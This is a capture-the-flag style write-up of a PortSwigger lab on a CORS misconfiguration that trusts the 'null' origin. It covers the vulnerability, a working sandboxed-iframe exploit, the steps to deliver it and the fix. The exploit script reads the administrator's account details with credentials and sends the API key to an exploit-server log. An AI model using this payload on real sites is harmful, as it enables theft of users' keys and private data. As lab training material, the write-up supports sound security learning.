# PortSwigger Lab — CORS Vulnerability With Trusted Null Origin

**Lab:** CORS vulnerability with trusted null origin
**Category:** CORS (Cross-Origin Resource Sharing)
**Difficulty:** APPRENTICE
**Lab page:** https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack
**Instance:** https://0a6000f804839be5806b03d000fc00df.web-security-academy.net/
**Solved:** 28 November 2026 — the victim's (administrator's) API key was exfiltrated and submitted; verified "Congratulations, you solved the lab!" banner on the instance home page.

## Vulnerability Type
CORS misconfiguration — the site whitelists the `null` origin (`Access-Control-Allow-Origin: null` with `Access-Control-Allow-Credentials: true`). The `null` origin is sent by sandboxed iframes and by `data:`/redirected contexts, so an attacker can make the victim's browser send a credentialed request that appears to come from `null` and read the response.

## Objective
Read the victim's (administrator's) API key from `/accountDetails` via a null-Origin cross-origin request and submit it as the solution.

## Solution
1. Logged in as `wiener:peter` and probed `/accountDetails`: with `Origin: null` the response came back with `Access-Control-Allow-Origin: null` and `Access-Control-Allow-Credentials: true` — the null origin is whitelisted. (An ordinary `Origin: https://evil.com` was NOT reflected, so the plain Lab 1 payload would not work here.)
2. Stored this exploit HTML on the lab's exploit server (exploit-0a36006304609b288059027a012000bf):
   ```html
   <iframe sandbox="allow-scripts" srcdoc="<script>
   var req = new XMLHttpRequest();
   req.onload = reqListener;
   req.open('get','https://0a6000f804839be5806b03d000fc00df.web-security-academy.net/accountDetails',true);
   req.withCredentials = true;
   req.send();
   function reqListener() {
     location = 'https://exploit-0a36006304609b288059027a012000bf.exploit-server.net/log?key=' + encodeURIComponent(this.responseText);
   };
   </script>"></iframe>
   ```
   The `sandbox="allow-scripts"` attribute forces the iframe's origin to be `null` (sandboxed iframes get an opaque origin), so its request to `/accountDetails` carries `Origin: null` — exactly the whitelisted value — and the response is readable. The key is exfiltrated to the exploit-server log.
3. Clicked "Deliver exploit to victim". The victim bot visited the exploit page, the sandboxed iframe fetched the administrator's `/accountDetails`, and the log recorded it (username `administrator`).
4. Submitted the exfiltrated API key via `POST /submitSolution` with `answer=<key>` → `{"correct":true}`; the home page banner confirmed the lab solved.

## Practical Explanation
The `null` origin is not "no origin" — it is a real, sendable origin that sandboxed iframes and some redirects produce. Whitelisting it is the same as whitelisting any attacker who can put a sandboxed iframe on a page. The fix is the same as for any CORS misconfiguration: never whitelist `null`, whitelist only exact trusted origins, and never combine a broad origin list with credentials.

## Lessons Learned
- `sandbox="allow-scripts"` on an iframe makes its requests carry `Origin: null` — that is the standard way to exploit a null-origin trust.
- When an arbitrary origin is NOT reflected, test the special origins (`null`, and subdomains) before assuming the lab is not exploitable.
- Always verify with the "Congratulations, you solved the lab!" banner, not just with the request succeeding — and submit the VICTIM's key, not your own.
